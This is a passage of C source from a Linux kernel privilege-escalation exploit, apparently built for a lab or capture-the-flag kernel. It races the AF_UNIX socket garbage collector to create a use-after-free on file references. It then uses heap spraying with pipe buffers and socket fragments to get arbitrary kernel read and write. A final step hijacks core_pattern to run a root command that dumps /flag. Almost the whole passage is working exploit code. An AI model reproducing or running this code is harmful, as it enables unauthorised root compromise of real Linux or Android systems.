        spray_refleak_probe(peek_count, hit_fifo);

    memcpy(ctx->peeked_fds, peeked_fds, sizeof(peeked_fds));
    ctx->peek_count = peek_count;
    ctx->victim_fd = victim;

    return NULL;
}

/* Ask the lab kernel for file_count() of one of our fds.  The kernel holds a
 * temporary reference while it reads, and reports the count including it. */
static int fd_count_probe(int fd) {
    char b[32];
    int n, f;
    f = open("/proc/unxdbg_fd", O_WRONLY);
    if (f < 0) return -1;
    n = snprintf(b, sizeof b, "%d", fd);
    if (write(f, b, n) != n) { close(f); return -1; }
    close(f);
    f = open("/proc/unxdbg_fd", O_RDONLY);
    if (f < 0) return -1;
    n = read(f, b, sizeof b - 1);
    close(f);
    if (n <= 0) return -1;
    b[n] = 0;
    return atoi(b) - 1;
}

static void unxdbg_reset(void) {
    int fd = open("/proc/unxdbg_reset", O_WRONLY);
    if (fd >= 0) { ssize_t w = write(fd, "1", 1); (void)w; close(fd); }
}

static void sync_gc_lock_close(void)
{
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) == 0) {
        send_fd(sv[0], sv[0]);
        close(sv[0]);
        close(sv[1]);
    }
}

static void *sync_gc_thread(void *arg)
{
    (void)arg;
    pin_cpu(g_gc_cpu);
    pthread_barrier_wait(&g_sync_bar);
    trigger_gc();
    sched_yield();
    return NULL;
}

/* Deterministic race variant.  See the globals above.  The big MSG_PEEK is
 * frozen inside scm_fp_dup() by the existing pstall preemption, with its
 * deadline armed dynamically right before the peek. */
static void *sync_contend_thread(void *arg)
{
    int cpu = (int)(intptr_t)arg;
    pin_cpu(cpu);
    while (!g_contend_go)
        CPU_RELAX();
    struct timespec end, now;
    clock_gettime(CLOCK_MONOTONIC, &end);
    timespec_add_ns(&end, 1000000000L);
    do {
        for (int i = 0; i < g_contend_nfds; i++) {
            int d = dup(g_contend_fds[i]);
            if (d >= 0) {
                close(d);
                g_contend_ops++;
            }
        }
        if (g_contend_stop)
            break;
        clock_gettime(CLOCK_MONOTONIC, &now);
    } while (timespec_diff_ns(&end, &now) > 0);
    return NULL;
}

static void *sync_trig_thread(void *arg)
{
    (void)arg;
    pin_cpu(2);
    int seen = 0;
    while (!g_sync_stop) {
        int r = __atomic_load_n(&g_sync_round, __ATOMIC_ACQUIRE);
        if (r != seen) {
            seen = r;
            busywait_ns(g_sync_tdelay_ns);
            if (!g_sync_stop)
                trigger_gc();
        } else {
            CPU_RELAX();
        }
    }
    return NULL;
}

static void trigger_vuln_race_sync(exploit_ctx *ctx)
{
    unxdbg_reset();
    ctx->start_time_set.store(0);
    step_mark(20);

    if (g_sweep_mb > 0 && !g_sweep_buf) {
        size_t bytes = (size_t)g_sweep_mb << 20;
        void *p = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
        if (p != MAP_FAILED) {
            memset(p, 0, bytes);
            g_sweep_buf = (char *)p;
        }
    }

    if (g_sync_rand) {
        unsigned x = (unsigned)(now_ns_unx() & 0x7fffffff) ^ (unsigned)getpid();
        x = x * 1103515245u + 12345u;
        g_sync_kw_ns = 50000L + (long)(x % 250001u);
        x = x * 1103515245u + 12345u;
        g_sync_gc_ns = (long)(x % 10001u);
        x = x * 1103515245u + 12345u;
        g_sync_stall_off_ns = (long)(x % 8001u);
    }

    /* Anchor the race to an absolute T_start so a pre-armed timerfd burst can
     * land inside scm_fp_dup().  The spray threads sleep until
     * T_start + g_sync_spray_at_ns so they do not disturb GC1's walk but are
     * saturating kmalloc-4k while GC2 frees the victim scm_fp_list. */
    struct timespec t_race, t_burst;
    clock_gettime(CLOCK_MONOTONIC, &t_race);
    long race_lead = g_sync_burst_n >= 100000 ? 600000000L :
                     g_sync_burst_n > 0 ? 350000000L : 20000000L;
    timespec_add_ns(&t_race, race_lead);
    t_burst = t_race;
    if (g_sync_burst_n > 0)
        timespec_add_ns(&t_burst, g_sync_burst_at_ns);
    long t_burst_abs = ts_to_ns(&t_burst);
    g_spray_t0 = t_race;
    if (g_sync_burst_n > 0)
        timespec_add_ns(&g_spray_t0, g_sync_spray_at_ns);
    g_spray_go = 0;
    g_spray_stop = 0;
    if (g_spray_ncpus > 0 || g_peek_spray_ncpus > 0)
        start_spray_storm();
    g_spray_go = 1;
    /* Arm the timerfd burst on the recv CPU so its hrtimer interrupt freezes
     * the MSG_PEEK thread, not some other CPU's GC worker. */
    pin_cpu(g_recv_cpu);
    if (g_sync_burst_n > 0)
        arm_burst(g_sync_burst_n, &t_burst);

    /* Start pstall machinery; the deadline is armed later. */
    g_pstall_word = 0;
    g_pstall_done = 0;
    g_pstall_armed = 0;
    g_pstall_dur_ns = g_sync_stall_dur_ns;
    pthread_t pw, ps;
    int have_pw = 0, have_ps = 0;
    if (!g_sync_probe && g_sync_pstall && g_sync_burst_n == 0) {
        have_pw = (pthread_create(&pw, NULL, pstall_waker, NULL) == 0);
        if (have_pw) pthread_detach(pw);
        have_ps = (pthread_create(&ps, NULL, pstall_thread, NULL) == 0);
        if (have_ps) pthread_detach(ps);
    }

    if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_sync_syncsv) != 0)
        exit(1);
    {
        /* sync fd must NOT be a unix socket: wait_for_unix_gc() would call
         * flush_work(&unix_gc_work) once user->unix_inflight >= 2024 (which
         * the 251 inflight pipes push us over), making sync wait for GC2 too. */
        int sp[2];
        if (pipe(sp) != 0)
            exit(1);
        g_sync_syncfd = sp[0];
    }
    g_sync_round = 0;
    g_sync_stop = 0;
    g_sync_used_round = 0;
    g_sync_block_ns = 0;
    /* f_count cacheline contention to stretch scm_fp_dup()'s 251 get_file()
     * calls past the GC purge. */
    pthread_t cth[2];
    int have_cth = 0;
    if (g_contend) {
        g_contend_nfds = 0;
        for (int i = 0; i < NUM_SCM_PIPES && i < 256; i++)
            g_contend_fds[g_contend_nfds++] = ctx->scm_pipes[i].write;
        g_contend_stop = 0;
        g_contend_go = 0;
        g_contend_ns = 100000000L;
        for (int k = 0; k < 2; k++) {
            int cpu = (k == 0) ? g_contend_cpu : 6;
            if (pthread_create(&cth[k], NULL, sync_contend_thread,
                               (void *)(intptr_t)cpu) == 0) {
                pthread_detach(cth[k]);
                have_cth++;
            }
        }
        g_contend_go = 1;
        for (int w = 0; w < 200 && g_contend_ops == 0; w++)
            usleep(100);
    }

    pin_cpu(g_recv_cpu);
    pthread_barrier_init(&g_sync_bar, NULL, 2);

    /* Create the sync threads early: the GC thread blocks at the barrier and
     * the trigger thread spins on CPU2.  Main then busy-waits to T_start, so
     * sleep/thread-creation latency cannot delay t0 and let the burst fire
     * before GC1 even starts. */
    pthread_t gch, tth;
    if (pthread_create(&gch, NULL, sync_gc_thread, NULL) != 0)
        exit(1);
    if (pthread_create(&tth, NULL, sync_trig_thread, NULL) != 0)
        exit(1);
    pthread_detach(tth);

    if (g_sweep_buf) {
        /* Evict the 251 pipe file structs from this CPU's caches so the
         * scm_fp_dup() get_file() loop becomes a long run of misses. */
        struct timespec sweep_end = t_race;
        timespec_sub_ns(&sweep_end, g_sync_pregc ? 5000000L : 1000000L);
        struct timespec now_ts;
        clock_gettime(CLOCK_MONOTONIC, &now_ts);
        if (timespec_diff_ns(&sweep_end, &now_ts) > 0)
            thrash_until(&sweep_end);
    }

    if (g_sync_pregc) {
        /* Run a harmless GC (receiver is still open, so the SCC is alive)
         * shortly before T_start.  This groups the unix graph and wakes the
         * unbound workqueue worker, so GC1 starts promptly when the barrier
         * fires instead of paying a millisecond-scale wakeup latency. */
        struct timespec pre = t_race;
        timespec_sub_ns(&pre, 5000000L);
        struct timespec now_ts;
        clock_gettime(CLOCK_MONOTONIC, &now_ts);
        if (timespec_diff_ns(&pre, &now_ts) > 0)
            wait_abs_sleep(&pre);
        trigger_gc();
    }
    spin_abs(&t_race);
    long t_race_abs = ts_to_ns(&t_race);
    long t_start_now = now_ns_unx();
    if (t_start_now > t_race_abs + 30000L) {
        printf("[SYNC] start late by %ld ns, aborting attempt\n",
               t_start_now - t_race_abs);
        fflush(stdout);
        _exit(g_under_eof ? 5 : 1);
    }
    long t0 = t_start_now;
    pthread_barrier_wait(&g_sync_bar);
    /* Poll for the first GC's walk: send_fd() takes unix_gc_lock, so it blocks
     * exactly while a GC is walking.  A helper triggers another unix_gc()
     * 20us after each round starts, i.e. while we are blocked in send_fd();
     * that queues GC2, and our lock waiter returns right when GC1 unlocks. */
    for (int i = 0; i < g_sync_nround; i++) {
        __atomic_store_n(&g_sync_round, i + 1, __ATOMIC_RELEASE);
        long a = now_ns_unx();
        send_fd(g_sync_syncsv[0], g_sync_syncfd);
        long b = now_ns_unx();
        g_sync_block_ns = b - a;
        if (g_sync_block_ns >= g_sync_thresh_ns) {
            g_sync_used_round = i + 1;
            break;
        }
        busywait_ns(g_sync_gap_ns);
    }
    g_sync_stop = 1;
    long t_sync = now_ns_unx();

    struct timespec t_peek_start, t_peek_end;
    int victim = -1;
    int peeked_fds[SCM_MAX_FD];
    int peek_count = -1;
    long peek_ns = 0;
    long t_recv = 0, t_close = 0;

    if (g_sync_burst_n > 0) {
        long burst_remain = t_burst_abs - t_sync;
        if (burst_remain < g_sync_burst_min_remain_ns) {
            printf("[SYNC] burst miss remain=%ld round=%d block=%ld sync=%ld\n",
                   burst_remain, g_sync_used_round, g_sync_block_ns,
                   t_sync - t0);
            fflush(stdout);
            _exit(g_under_eof ? 5 : 1);
        }
        /* GC2 starts right after t_sync: wait a few microseconds for its
         * victim check, then fetch the victim fd and close the receiver well
         * before the receiver check at the end of GC2's walk.  Do NOT wait
         * until T_burst for this, otherwise early GC1 unlocks miss the
         * receiver window. */
        long recv_at = t_sync + g_sync_burst_recv_delay_ns;
        long latest_recv = t_burst_abs - g_sync_burst_off_ns - 20000L;
        if (recv_at > latest_recv)
            recv_at = latest_recv;
        while (now_ns_unx() < recv_at)
            CPU_RELAX();
        victim = recv_fd(ctx->receiver_fd, MSG_PEEK | MSG_DONTWAIT);
        t_recv = now_ns_unx();
        close(ctx->receiver_fd);
        t_close = now_ns_unx();
        long peek_at = t_burst_abs - g_sync_burst_off_ns;
        while (now_ns_unx() < peek_at)
            CPU_RELAX();
        if (now_ns_unx() >= t_burst_abs) {
            printf("[SYNC] burst already fired before peek (remain=%ld)\n",
                   t_burst_abs - now_ns_unx());
            fflush(stdout);
            _exit(g_under_eof ? 5 : 1);
        }
        clock_gettime(CLOCK_MONOTONIC, &t_peek_start);
        peek_count = recv_fds_len(victim, MSG_PEEK | MSG_DONTWAIT, peeked_fds,
                                  SCM_MAX_FD, g_peek_data);
        clock_gettime(CLOCK_MONOTONIC, &t_peek_end);
        peek_ns = timespec_diff_ns(&t_peek_end, &t_peek_start);
        long t_peek_start_abs = ts_to_ns(&t_peek_start);
        if (have_cth)
            g_contend_stop = 1;
        setpriority(PRIO_PROCESS, (id_t)syscall(SYS_gettid), 0);
        pthread_join(gch, NULL);
        printf("[SYNC] peek n=%d ns=%ld round=%d block=%ld sync=%ld remain0=%ld recv_at=%ld close_at=%ld peek_at=%ld sw=%ld\n",
               peek_count, peek_ns, g_sync_used_round, g_sync_block_ns,
               t_sync - t0, burst_remain, t_recv - t_burst_abs,
               t_close - t_burst_abs, t_peek_start_abs - t_burst_abs,
               g_sweep_passes);
        fflush(stdout);
    } else {
        busywait_ns(g_sync_gc_ns);
        victim = recv_fd(ctx->receiver_fd, MSG_PEEK | MSG_DONTWAIT);
        t_recv = now_ns_unx();
        close(ctx->receiver_fd);
        t_close = now_ns_unx();
        printf("[SYNC] round=%d block=%ld sync=%ld recv=%ld close=%ld victim=%d cts=%d cops=%ld\n",
               g_sync_used_round, g_sync_block_ns, t_sync - t0, t_recv - t_sync,
               t_close - t_recv, victim, have_cth, g_contend_ops);
        fflush(stdout);

        if (g_sync_probe) {
            usleep(100000);
            char pb;
            errno = 0;
            ssize_t pn = recv(victim, &pb, 1, MSG_PEEK | MSG_DONTWAIT);
            int pur = (pn < 0 && errno == EAGAIN);
            printf("[SYNCP] round=%d block=%ld sync=%ld recv=%ld close=%ld purged=%d errno=%d cpu=%d\n",
                   g_sync_used_round, g_sync_block_ns, t_sync - t0,
                   t_recv - t_sync, t_close - t_recv, pur, errno, sched_getcpu());
            fflush(stdout);
            _exit(pur ? 3 : 4);
        }

        if (g_sync_peek_ns > 0)
            busywait_ns(g_sync_peek_ns);

        int s_tfd = -1;
        if (g_sync_timer_us > 0) {
            s_tfd = timerfd_create(CLOCK_MONOTONIC, TFD_NONBLOCK | TFD_CLOEXEC);
            if (s_tfd >= 0) {
                struct itimerspec its;
                memset(&its, 0, sizeof its);
                its.it_value.tv_nsec = 1000;
                its.it_interval.tv_nsec = (long)g_sync_timer_us * 1000L;
                timerfd_settime(s_tfd, 0, &its, NULL);
            }
        }
        if (have_pw && have_ps) {
            struct timespec t_arm;
            clock_gettime(CLOCK_MONOTONIC, &t_arm);
            g_dbg_peek_time = t_arm;
            g_pstall_deadline_ns = ts_to_ns(&t_arm) + g_sync_stall_off_ns;
            __atomic_store_n(&g_pstall_armed, 1, __ATOMIC_RELEASE);
            set_sched_idle();
        }
        if (g_sync_prepeek_ns > 0)
            busywait_ns(g_sync_prepeek_ns);

        clock_gettime(CLOCK_MONOTONIC, &t_peek_start);
        peek_count = recv_fds_len(victim, MSG_PEEK | MSG_DONTWAIT, peeked_fds,
                                  SCM_MAX_FD, g_peek_data);
        clock_gettime(CLOCK_MONOTONIC, &t_peek_end);
        peek_ns = timespec_diff_ns(&t_peek_end, &t_peek_start);
        setpriority(PRIO_PROCESS, (id_t)syscall(SYS_gettid), 0);
        if (have_cth)
            g_contend_stop = 1;
        if (s_tfd >= 0) {
            struct itimerspec zero;
            memset(&zero, 0, sizeof zero);
            timerfd_settime(s_tfd, 0, &zero, NULL);
            close(s_tfd);
        }
        pthread_join(gch, NULL);

        printf("[SYNC] peek n=%d ns=%ld\n", peek_count, peek_ns);
        fflush(stdout);
    }

    bool purged;
    if (peek_count == NUM_SCM_PIPES && g_qcheck)
        purged = check_receive_queue_is_purged(victim);
    else
        purged = true;
    printf("[SYNC] purged=%d\n", (int)purged);
    fflush(stdout);

    int hit_fifo = 0;
    if (purged && peek_count > 0) {
        int fifo = 0;
        for (int i = 0; i < peek_count; i++) {
            char lnk[64] = {0}, path[64];
            snprintf(path, sizeof(path), "/proc/self/fd/%d", peeked_fds[i]);
            ssize_t n = readlink(path, lnk, sizeof(lnk) - 1);
            if (n > 0 && !strncmp(lnk, "pipe:", 5))
                fifo++;
        }
        hit_fifo = fifo;
    }
    printf("[SYNC] fifo=%d\n", hit_fifo);
    fflush(stdout);

    if (!purged) {
        fflush(stdout);
        exit(g_under_eof ? 5 : 1);
    }

    usleep(GC_PURGING_TIME);
    if (g_under_eof)
        spray_refleak_probe(peek_count, hit_fifo);

    memcpy(ctx->peeked_fds, peeked_fds, sizeof(peeked_fds));
    ctx->peek_count = peek_count;
    ctx->victim_fd = victim;
    if (g_under_eof)
        g_under_n = peek_count;
    pin_cpu(0);
}

static void trigger_vuln_race(exploit_ctx *ctx) {
    if (g_sync_race) {
        trigger_vuln_race_sync(ctx);
        close_burst_fds();
        return;
    }
    unxdbg_reset();
    ctx->start_time_set.store(0);

    if (g_sweep_mb > 0 && !g_sweep_buf) {
        size_t bytes = (size_t)g_sweep_mb << 20;
        void *p = mmap(NULL, bytes, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
        if (p != MAP_FAILED) {
            /* Fault the pages in now, outside the timed region, so the
             * sweep itself only pays cache misses. */
            memset(p, 0, bytes);
            g_sweep_buf = (char *)p;
        }
    }

    pthread_t gc_handle, recv_handle;
    pthread_create(&gc_handle,   NULL, race_gc_thread,   ctx);
    pthread_create(&recv_handle, NULL, race_recv_thread, ctx);
    pthread_join(gc_handle, NULL);
    pthread_join(recv_handle, NULL);
    close_burst_fds();
}


static void privesc_core_pattern() {
    struct stat cp_stat;
    stat("/proc/sys/kernel/core_pattern", &cp_stat);
    mode_t mode = cp_stat.st_mode & 0777;
    printf("core_pattern permissions: %04o\n", mode);

    // The mode now is 0666
    if (!(mode & 0002))
        return;

    printf("\033[32m[SUCCESS!] core_pattern is now world-writable!\033[0m\n");

    const char *payload = "|/bin/dd if=/flag of=/dev/kmsg";
    int cp_fd = open("/proc/sys/kernel/core_pattern", O_WRONLY);
    (void)write(cp_fd, payload, strlen(payload));

    // Bump f_count of all files of the process to prevent the kernel panic
    // then fput()ing a file with f_count == 0
    pid_t f_count_bump_pid = fork();
    if (f_count_bump_pid == 0) {
        unshare(CLONE_FILES);
        while (1) {
            // @sleep(desc="hold the references forever")
            sleep(1);
        }
    }

    pid_t crash_pid = fork();
    if (crash_pid == 0) {
        prctl(PR_SET_DUMPABLE, 1);
        *(volatile int*)0 = 0;
        _exit(1);
    }

    // @sleep(desc="wait for core_pattern handler to output the flag")
    sleep(2);

    exit(0);
}


/* ── Setup helpers ────────────────────────────────────────────────── */

static void setup_nofile_limit(rlim_t limit) {
    struct rlimit rl;
    getrlimit(RLIMIT_NOFILE, &rl);
    printf("[+] RLIMIT_NOFILE soft=%lu hard=%lu\n", rl.rlim_cur, rl.rlim_max);
    if (limit > rl.rlim_max)
        limit = rl.rlim_max;
    rl.rlim_cur = limit;
    setrlimit(RLIMIT_NOFILE, &rl);
}

struct ctl_entry_hit {
    int page_delta;   // page = leaked_page + page_delta * struct_page_size
    int mode_offset;  // offset of the mode field within the page
};

// Build the fake pipe_buffers to read or write arbitrary pages
static void fake_pipe_buffers(exploit_ctx *ctx, void *buf, size_t buf_len,
                              uint64_t page, uint32_t offset, uint32_t len,
                              uint64_t ops, uint32_t flags)
{
    memset(buf, 0, buf_len);
    int n = (int)(buf_len / ctx->pipe_buffer_size);
    for (int s = 0; s < n; s++) {
        char *fpb = (char *)buf + s * ctx->pipe_buffer_size;
        *(uint64_t *)(fpb + ctx->pipe_buffer_off_page)   = page;
        *(uint32_t *)(fpb + ctx->pipe_buffer_off_offset) = offset;
        *(uint32_t *)(fpb + ctx->pipe_buffer_off_len)    = len;
        *(uint64_t *)(fpb + ctx->pipe_buffer_off_ops)    = ops;
        *(uint32_t *)(fpb + ctx->pipe_buffer_off_flags)  = flags;
    }
}

// Reads the krw_pipe->bufs and frees it as the skb fragment
static void read_and_free_pipe_buffers(int spray_socket, void *buf, size_t len) {
    read(spray_socket, buf, len);
}

// Writes the fake pipe_buffers to the krw_pipe->bufs page
static void write_pipe_buffers(int spray_socket, const void *buf, size_t len) {
    write(spray_socket, buf, len);
}

static void grow_pipe_buffers_to_order_2_page(exploit_ctx *ctx) {
    pipe_fds uaf_pipe = ctx->scm_pipes[NUM_SCM_PIPES - 1];
    int self = getpid();
    // PIPE_GROW_NUM_BUFFERS(250) rounded to 256 pipe_buffers = 10,240 bytes (Order-2)
    if (!g_no_tfs) tfs_begin();
    fcntl(uaf_pipe.write, F_SETPIPE_SZ, PIPE_GROW_NUM_BUFFERS * PAGE_SIZE);
    if (!g_no_tfs) tfs_end();
    uint64_t best = 0, best_cs = 0;
    for (int i = 0; !g_no_tfs && i < g_tfs_nev; i++) {
        struct tfs_evt *e = &g_tfs_ev[i];
        if (e->pid != self || e->type != 329) continue;
        if (e->req != 10240 || e->alloc != 16384) continue;
        if ((e->cs & CS_LOW_MASK) != (LINK_PIPE_RESIZE_RING_CS & CS_LOW_MASK)) continue;
        if (e->cs < LINK_PIPE_RESIZE_RING_CS) continue;
        if (e->cs - LINK_PIPE_RESIZE_RING_CS != g_slide) continue;
        if ((e->ptr & 0x3fff) != 0) continue;
        best = e->ptr; best_cs = e->cs;
    }
    if (best && best_cs) {
        g_uaf_bufs_addr = best;
        printf("[LEAK] bufs=0x%llx resize_cs=0x%llx slide=0x%llx ev=%d\n",
               (unsigned long long)best, (unsigned long long)best_cs,
               (unsigned long long)g_slide, g_tfs_nev);
    } else {
        printf("[LEAK] bufs NOT FOUND (ev=%d)\n", g_tfs_nev);
    }
    fflush(stdout);
    step9_publish_prep();
}

// Every pipe() accounts PIPE_DEF_BUFFERS (16) pages against the user's
// pipe-user-pages-soft limit.  When the fpl undercount leaks a decoy pipe's
// pipe_inode_info (the write file is freed while the alias fd still points at
// it, so its pipe_release never runs again), those pages stay charged to
// uid 2000 and after a few attempts every new pipe() is created with only
// PIPE_MIN_DEF_BUFFERS slots; F_SETPIPE_SZ then fails with EPERM.  Shrink the
// decoys right after creation: the accounting drops to one page per pipe and
// the leak no longer poisons the following attempts.
static void shrink_pipe(int fd) {
    fcntl(fd, F_SETPIPE_SZ, PAGE_SIZE);
}

static void full_pipe_inode_info(exploit_ctx *ctx) {
    for (int i = 0; i < NUM_PIPE_INODE_HOLD; i++) {
        if (pipe(ctx->hold_pipes[i]) < 0)
            exit(1);
        shrink_pipe(ctx->hold_pipes[i][0]);
    }
}

// Frees allocations in pipe_inode_info cache (kmalloc-cg-192)
// fcntl resize on the UAF pipe corrupts their pipe_inode_info slot
// by writing nr_slots to the freelist pointer
static void drain_pipe_inode_info(exploit_ctx *ctx) {
    for (int i = 0; i < NUM_PIPE_INODE_HOLD; i++) {
        close(ctx->hold_pipes[i][0]);
        close(ctx->hold_pipes[i][1]);
    }
}

// Prepare sockets which will share one of skb fragments with krw_pipe->bufs
static void create_unix_sockets_for_order_2_page_spraying(exploit_ctx *ctx) {
    for (int i = 0; i < NUM_SPRAY_SOCKETS; i++) {
        socketpair(AF_UNIX, SOCK_STREAM, 0, ctx->spray_svs[i]);
    }
    /* Fault the spray payload in now, before Step 7 frees the UAF pipe's
     * order-2 buffer array.  If this happens in Step 8 the four anonymous
     * page faults sit exactly between the free and the order-2 SKB-fragment
     * spray and can split the freed buddy block into order-0 pages, so the
     * spray misses it and Step 9 kfree()s an order-0 page. */
    if (!ctx->spray_page) {
        ctx->spray_page = (char *)malloc(ORDER_2_PAGE_SIZE);
        if (!ctx->spray_page)
            exit(1);
        memset(ctx->spray_page, SPRAY_FILL_BYTE, ORDER_2_PAGE_SIZE);
    }

    /* Warm the whole send/recv path now, while the UAF pipe's buffer array
     * is still allocated.  A 16 KiB stream write needs an skb head from
     * skbuff_head_cache plus an order-2 fragment page; if either of those
     * has to grow its slab or take a page for the first time in Step 8, that
     * allocation can split the freshly freed order-2 buddy block before the
     * fragment allocation gets to it (Step 9 then kfree()s an order-0 page).
     * Send and drain one 16 KiB message per socket: the caches end up with
     * free objects and the buddy lists with order-2 blocks. */
    char *rb = (char *)malloc(ORDER_2_PAGE_SIZE);
    if (rb) {
        for (int i = 0; i < NUM_SPRAY_SOCKETS; i++) {
            if (write(ctx->spray_svs[i][1], ctx->spray_page,
                      ORDER_2_PAGE_SIZE) != ORDER_2_PAGE_SIZE)
                continue;
            size_t got = 0;
            while (got < ORDER_2_PAGE_SIZE) {
                ssize_t n = read(ctx->spray_svs[i][0], rb,
                                 ORDER_2_PAGE_SIZE - got);
                if (n <= 0)
                    break;
                got += (size_t)n;
            }
        }
        free(rb);
    }
}

// krw_pipe's pipe_buffers will be the same as a fragment page inside a spray unix socket
// so we can free it by recv(spray_socket) and fill with write(spray_socket)
static void create_pipe_for_arbitrary_krw(exploit_ctx *ctx) {
    pipe(ctx->krw_pipe);
    fcntl(ctx->krw_pipe[1], F_SETPIPE_SZ, PIPE_GROW_NUM_BUFFERS * PAGE_SIZE);
    fcntl(ctx->krw_pipe[0], F_SETFL, O_NONBLOCK);
}

// This will free uaf_pipe->bufs which we will reclaim further and use uaf_pipe as a freeing primitive
/* Lab-only stress: every eventfd() allocates a struct file from the same
 * per-CPU filp freelist that Step 7 frees the alias file into, so threads on
 * the chain CPU reproduce a busy phone stealing that slot. */
static void* file_spam_thread(void *arg) {
    (void)arg;
    while (!g_file_spam_stop) {
        int fd = eventfd(0, EFD_NONBLOCK);
        if (fd >= 0)
            close(fd);
    }
    return NULL;
}

static void start_file_spam(void) {
    for (int i = 0; i < g_file_spam; i++) {
        pthread_t t;
        if (pthread_create(&t, NULL, file_spam_thread, NULL) == 0)
            pthread_detach(t);
    }
}

static void free_pipe_buffers(exploit_ctx *ctx) {
    pipe_fds uaf_pipe = ctx->scm_pipes[NUM_SCM_PIPES - 1];
    int pre = g_pre_skbs;
    step_mark(70);

    if (pre < 0)
        pre = 0;
    if (pre > NUM_SPRAY_SOCKETS - 1)
        pre = NUM_SPRAY_SOCKETS - 1;
    /* Allocate these fragment skbs while pipe->bufs is still alive: they
     * cannot hold it, and every syscall removed here shortens the window in
     * which another task on this CPU can take the freed file slot. */
    for (int i = NUM_SPRAY_SOCKETS - pre; i < NUM_SPRAY_SOCKETS; i++)
        write(ctx->spray_svs[i][1], ctx->spray_page, ORDER_2_PAGE_SIZE);
    step_mark(72);
    /* Read end first: the pipe dies in the write end's release, so the freed
     * struct file and the freed pipe->bufs page appear in the same task_work
     * and the very next write can take both.  With the write end first, the
     * file slot is free for one whole syscall longer. */
    close(uaf_pipe.read);
    step_mark(74);
    close(uaf_pipe.write);
    step_mark(76);
}

/* The alias fd was installed by the undercounted scm_fp_dup(), so it holds no
 * reference on the victim's write file.  Closing scm_pipes[250] therefore
 * freed that file and, once the read end went too, the pipe_inode_info.  The
 * only way back to the pipe is through the freed file, so both slots must
 * still be untouched for Step 9 to act on our pipe.  F_GETPIPE_SZ is the
 * least invasive probe: it checks file->f_op, locks the pipe and reads
 * max_usage, and no other pipe of ours has the 256 slots we grew.  Anything
 * else means the slot was reused: never resize a stranger's pipe. */
static int alias_pipe_is_ours(int alias_fd) {
    step_mark(78);
    errno = 0;
    int gsz = fcntl(alias_fd, F_GETPIPE_SZ);
    step_mark(79);
    int gerr = errno;
    errno = 0;
    int fl = fcntl(alias_fd, F_GETFL);
    int flerr = errno;
    printf("[ALIAS] fd=%d getsz=%d errno=%d want=%d fl=%d flerr=%d\n",
           alias_fd, gsz, gerr, PIPE_GROWN_SZ, fl, flerr);
    fflush(stdout);
    return gsz == PIPE_GROWN_SZ;
}

/* The parent cannot see into a child that never returns from a syscall.
 * /proc/<pid>/stack prints the live kernel stack of our own child, which is
 * what says whether the freed object was reused (a lock spin) or the chain
 * is just scanning memory. */
static void dump_child_kernel_state(pid_t pid) {
    char path[64], buf[2048];
    int fd;
    printf("[WD] child %d still running after 5 s, dumping state\n", (int)pid);
    snprintf(path, sizeof(path), "/proc/%d/stack", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0) {
        printf("[WD] %s: errno=%d\n", path, errno);
    } else {
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        if (n > 0) { buf[n] = 0; printf("[WD] stack:\n%s", buf); }
        else printf("[WD] stack read=%zd errno=%d\n", n, errno);
        close(fd);
    }
    snprintf(path, sizeof(path), "/proc/%d/stat", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd >= 0) {
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        if (n > 0) { buf[n] = 0; printf("[WD] stat: %s\n", buf); }
        close(fd);
    }
    fflush(stdout);
}

/* Step 9 never ran, so nothing was freed twice and the slab freelist at
 * pipe->nr_accounted is untouched: the parent may retry in this boot. */
static void park_alias_stale(void) {
    if (g_attempt_reason)
        *g_attempt_reason = REASON_ALIAS_STALE;
    fflush(stdout);
    raise(SIGSTOP);
    for (;;)
        pause();
}

/* Step 7 has already freed the UAF pipe: the stale file, the pipe_inode_info
 * and the order-2 pipe_buffers page are gone.  A failure from here on cannot
 * be retried in the same boot (retrying after a post-free failure leaves the
 * freed objects to be reused and was observed to end in a panic), so park the
 * child and make the parent stop and ask for a reboot. */
static void park_step9_lost(void) {
    if (g_attempt_reason)
        *g_attempt_reason = REASON_CHAIN_LOST;
    printf("[STEP9] post-free failure, parking (reboot required before retry)\n");
    fflush(stdout);
    raise(SIGSTOP);
    for (;;)
        pause();
}

// Allocate several Order-2 pages so one of them will land on the uaf_pipe->bufs address
static void reclaim_pipe_buffers_with_skb_fragment(exploit_ctx *ctx) {
    step_mark(80);
    if (!ctx->spray_page) {
        ctx->spray_page = (char *)malloc(ORDER_2_PAGE_SIZE);
        if (!ctx->spray_page)
            exit(1);
        memset(ctx->spray_page, SPRAY_FILL_BYTE, ORDER_2_PAGE_SIZE);
    }
    int pre = g_pre_skbs;
    if (pre < 0)
        pre = 0;
    if (pre > NUM_SPRAY_SOCKETS - 1)
        pre = NUM_SPRAY_SOCKETS - 1;
    for (int i = 0; i < NUM_SPRAY_SOCKETS - pre; i++)
        write(ctx->spray_svs[i][1], ctx->spray_page, ORDER_2_PAGE_SIZE);
    step_mark(82);
}

// The UAF pipe now references an skb fragment in its uaf_pipe->bufs
// resizing it calls kfree(pipe->bufs) which frees the fragment page so we can reclaim it
// with the krw_pipe pipe_buffers
static void free_skb_fragment(exploit_ctx *ctx) {
    step_mark(90);
    step_mark(91);
    int uaf_alias_fd = ctx->peeked_fds[ctx->peek_count - 1];
    g_step9_alias_fd = uaf_alias_fd;
    g_step9_krw_w = ctx->krw_pipe[1];

    /* The freed pipe_inode_info sits in CPU 0's kmalloc-192 cache.  Create
     * fresh pipes on CPU 0 until one of them takes that exact slot, then
     * close that fresh pipe: free_pipe_info() returns the object to the head
     * of CPU 0's freelist.  F_GETPIPE_SZ() through the stale alias fd tells
     * us which max_usage we are looking at (256 slots while the slot is still
     * our freed pipe, a fresh pipe's 16/2 slots once it has been reclaimed). */
    int fresh[STEP9_FRESH_MAX_PIPES][2];
    int nfresh = 0, found = -1, found_gsz = 0, first_gsz = -1, rotate_probes = 0;
    for (int i = 0; i < STEP9_FRESH_MAX_PIPES; i++) {
        int pfd[2];
        if (pipe(pfd) < 0) break;
        fresh[nfresh][0] = pfd[0];
        fresh[nfresh][1] = pfd[1];
        nfresh++;
        errno = 0;
